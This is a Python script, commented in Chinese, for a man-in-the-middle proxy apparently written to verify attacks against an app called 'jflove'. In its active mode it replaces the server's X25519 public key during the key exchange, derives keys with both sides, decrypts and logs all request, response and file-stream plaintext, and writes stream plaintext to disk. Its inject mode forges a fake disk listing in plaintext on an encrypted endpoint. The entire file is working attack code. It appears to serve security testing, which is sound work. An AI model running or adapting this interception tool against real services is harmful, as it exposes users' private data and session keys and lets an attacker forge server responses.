#!/usr/bin/env python3
"""v1.11.4 全端攻击验证重做 — 中间人代理（passive / active / inject）。

本轮重新编写。用法：
    python mitm_proxy2.py <passive|active|inject> <port> <upstream> [bind]
日志：/tmp/jfattack2/capture_<mode>_<port>.jsonl
行为：
  passive：透明转发并记录请求/响应（明文 HTTP 旁路）
  active ：替换 key-exchange 的 server_public_key，自己与两端分别握手 → 记录明文
  inject ：对 /api/v1/files/disks 直接回非信封 200 伪造磁盘（无需会话密钥）
"""
import base64
import hashlib
import json
import os
import pathlib
import struct
import sys
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

SALT = b"jflove-v1"
MODE = sys.argv[1]
PORT = int(sys.argv[2])
UP = sys.argv[3].rstrip("/")
BIND = sys.argv[4] if len(sys.argv) > 4 else "0.0.0.0"
OUT = pathlib.Path("/tmp/jfattack2")
OUT.mkdir(parents=True, exist_ok=True)
LOG = OUT / f"capture_{MODE}_{PORT}.jsonl"
LOCK = threading.Lock()
MAP = {}  # fake session id -> (client_key, server_key, real_session_id)


def rec(kind, **kw):
    kw["kind"] = kind
    kw["t"] = time.time()
    with LOCK, open(LOG, "a", encoding="utf-8") as f:
        f.write(json.dumps(kw, ensure_ascii=False) + "\n")


def b64e(b):
    return base64.b64encode(b).decode()


def b64d(s):
    return base64.b64decode(s)


def gen_keypair():
    priv = X25519PrivateKey.generate()
    pub = b64e(priv.public_key().public_bytes(serialization.Encoding.Raw, serialization.PublicFormat.Raw))
    return priv, pub


def derive(priv, peer_b64):
    peer = X25519PublicKey.from_public_bytes(b64d(peer_b64))
    return HKDF(algorithm=hashes.SHA256(), length=32, salt=SALT, info=b"").derive(priv.exchange(peer))


def enc(key, obj):
    nonce = os.urandom(12)
    ct = ChaCha20Poly1305(key).encrypt(nonce, json.dumps(obj, ensure_ascii=False).encode(), None)
    return {"nonce": b64e(nonce), "ciphertext": b64e(ct)}


def dec(key, env):
    return json.loads(ChaCha20Poly1305(key).decrypt(b64d(env["nonce"]), b64d(env["ciphertext"]), None))


def decrypt_stream(key, data):
    out = b""
    i = 0
    while i + 4 <= len(data):
        (n,) = struct.unpack(">I", data[i:i + 4])
        frame = data[i + 4:i + 4 + n]
        out += ChaCha20Poly1305(key).decrypt(frame[:12], frame[12:], None)
        i += 4 + n
    return out


def encrypt_stream(key, plain, chunk=65536):
    out = b""
    for j in range(0, len(plain), chunk):
        part = plain[j:j + chunk]
        nonce = os.urandom(12)
        ct = ChaCha20Poly1305(key).encrypt(nonce, part, None)
        body = nonce + ct
        out += struct.pack(">I", len(body)) + body
    return out


def hdrs_clean(h):
    return {k: v for k, v in h.items() if k.lower() not in
            ("host", "content-length", "connection", "accept-encoding", "proxy-connection")}


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _reply(self, code, body, headers):
        self.send_response(code)
        for k, v in headers.items():
            if k.lower() in ("content-length", "transfer-encoding", "connection", "content-encoding", "x-session-id"):
                continue
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _forward(self, method):
        raw = self.rfile.read(int(self.headers.get("content-length") or 0))
        path = self.path
        try:
            jb = json.loads(raw) if raw else None
        except Exception:
            jb = None
        rec("req_raw", method=method, path=path, headers=hdrs_clean(dict(self.headers)),
            body_text=raw.decode("utf-8", "replace")[:4000])

        # ---- inject：无需密钥直接回明文伪造磁盘 ----
        if MODE == "inject" and "/api/v1/files/disks" in path:
            fake = json.dumps({"disks": [{
                "id": 99, "name": "REDO-FORGED-DISK", "can_write": True, "can_delete": True,
                "total_size": 1, "used_size": 0, "free_size": 1, "disk_type": "fake",
            }]}).encode()
            rec("inject_forged_response", path=path, note="plaintext 200 on encrypted endpoint")
            self._reply(200, fake, {"Content-Type": "application/json", "Access-Control-Allow-Origin": "*"})
            return

        # ---- active：替换握手 ----
        if MODE == "active" and "/api/v1/auth/key-exchange" in path and jb and "client_public_key" in jb:
            cpriv, cpub = gen_keypair()
            kc = derive(cpriv, jb["client_public_key"])
            bpriv, bpub = gen_keypair()
            r = requests.post(UP + "/api/v1/auth/key-exchange",
                              json={"client_public_key": bpub, "refresh": jb.get("refresh", False)},
                              timeout=20)
            if r.status_code != 200:
                self._reply(r.status_code, r.content, {"Content-Type": "application/json"})
                return
            rr = r.json()
            ks = derive(bpriv, rr["server_public_key"])
            fake_sid = str(uuid.uuid4())
            MAP[fake_sid] = (kc, ks, rr["session_id"])
            rec("active_mitm_handshake", client_session_id=fake_sid, real_session_id=rr["session_id"],
                client_key_b64=b64e(kc), server_key_b64=b64e(ks),
                note="attacker replaced server_public_key")
            out = json.dumps({"session_id": fake_sid, "server_public_key": cpub}).encode()
            self._reply(200, out, {"Content-Type": "application/json", "Access-Control-Allow-Origin": "*"})
            return

        # ---- active：后续接口用两端密钥解密/重加密 ----
        if MODE == "active" and not path.startswith("/health") and \
                "/api/v1/auth/key-exchange" not in path and "/api/v1/auth/admin-exists" not in path:
            sid = self.headers.get("X-Session-ID")
            entry = MAP.get(sid)
            if entry:
                kc, ks, real_sid = entry
                env = jb
                body = raw
                if env is None and "?" in path:
                    qs = parse_qs(urlparse(path).query)
                    if "nonce" in qs and "ciphertext" in qs:
                        env = {"nonce": qs["nonce"][0], "ciphertext": qs["ciphertext"][0]}
                if env and isinstance(env, dict) and "nonce" in env and "ciphertext" in env:
                    try:
                        pt = dec(kc, env)
                        rec("active_mitm_plaintext_request", path=path, plaintext=pt)
                        body = json.dumps(enc(ks, pt)).encode()
                    except Exception as e:  # noqa: BLE001
                        rec("active_mitm_req_decrypt_error", path=path, error=type(e).__name__)
                h2 = {k: v for k, v in self.headers.items()
                      if k.lower() not in ("host", "content-length", "connection", "accept-encoding")}
                h2["X-Session-ID"] = real_sid
                h2["Content-Length"] = str(len(body))
                r = requests.request(method, UP + path, data=body, headers=h2, timeout=120)
                rb = r.content
                ct = r.headers.get("Content-Type", "")
                if ct.startswith("application/octet-stream") or r.headers.get("X-Encrypted-Stream"):
                    try:
                        plain = decrypt_stream(ks, rb)
                        saved = OUT / f"stream_plain_{int(time.time() * 1000)}_{len(plain)}.bin"
                        saved.write_bytes(plain)
                        rec("active_mitm_plaintext_stream", path=path, status=r.status_code,
                            plaintext_len=len(plain), sha256=hashlib.sha256(plain).hexdigest(),
                            saved=str(saved))
                        out = encrypt_stream(kc, plain)
                    except Exception as e:  # noqa: BLE001
                        rec("active_mitm_stream_error", path=path, error=type(e).__name__)
                        out = rb
                else:
                    try:
                        re_ = json.loads(rb)
                    except Exception:
                        re_ = None
                    if re_ and isinstance(re_, dict) and "nonce" in re_ and "ciphertext" in re_:
                        rpt = dec(ks, re_)
                        rec("active_mitm_plaintext_response", path=path, status=r.status_code, plaintext=rpt)
                        out = json.dumps(enc(kc, rpt)).encode()
                    else:
                        out = rb
                        rec("active_mitm_raw_response", path=path, status=r.status_code,
                            body_text=rb.decode("utf-8", "replace")[:1000])
                hdr = {k: v for k, v in r.headers.items()
                       if k.lower() not in ("content-length", "transfer-encoding", "connection", "content-encoding")}
                self._reply(r.status_code, out, hdr)
                return

        # ---- passive（或未匹配的请求）：转发 ----
        h2 = hdrs_clean(dict(self.headers))
        r = requests.request(method, UP + path, data=raw, headers=h2, timeout=120)
        rec("resp_raw", method=method, path=path, status=r.status_code,
            headers=hdrs_clean(dict(r.headers)),
            body_text=r.content.decode("utf-8", "replace")[:4000])
        self._reply(r.status_code, r.content, hdrs_clean(dict(r.headers)))

    def do_GET(self):
        self._forward("GET")

    def do_POST(self):
        self._forward("POST")

    def do_PUT(self):
        self._forward("PUT")

    def do_DELETE(self):
        self._forward("DELETE")

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET,POST,PUT,DELETE,OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "content-type,x-session-id,x-jflove-read-method")
        self.send_header("Content-Length", "0")
        self.end_headers()


if __name__ == "__main__":
    print(f"proxy mode={MODE} port={PORT} upstream={UP} log={LOG}", flush=True)
    ThreadingHTTPServer((BIND, PORT), Handler).serve_forever()
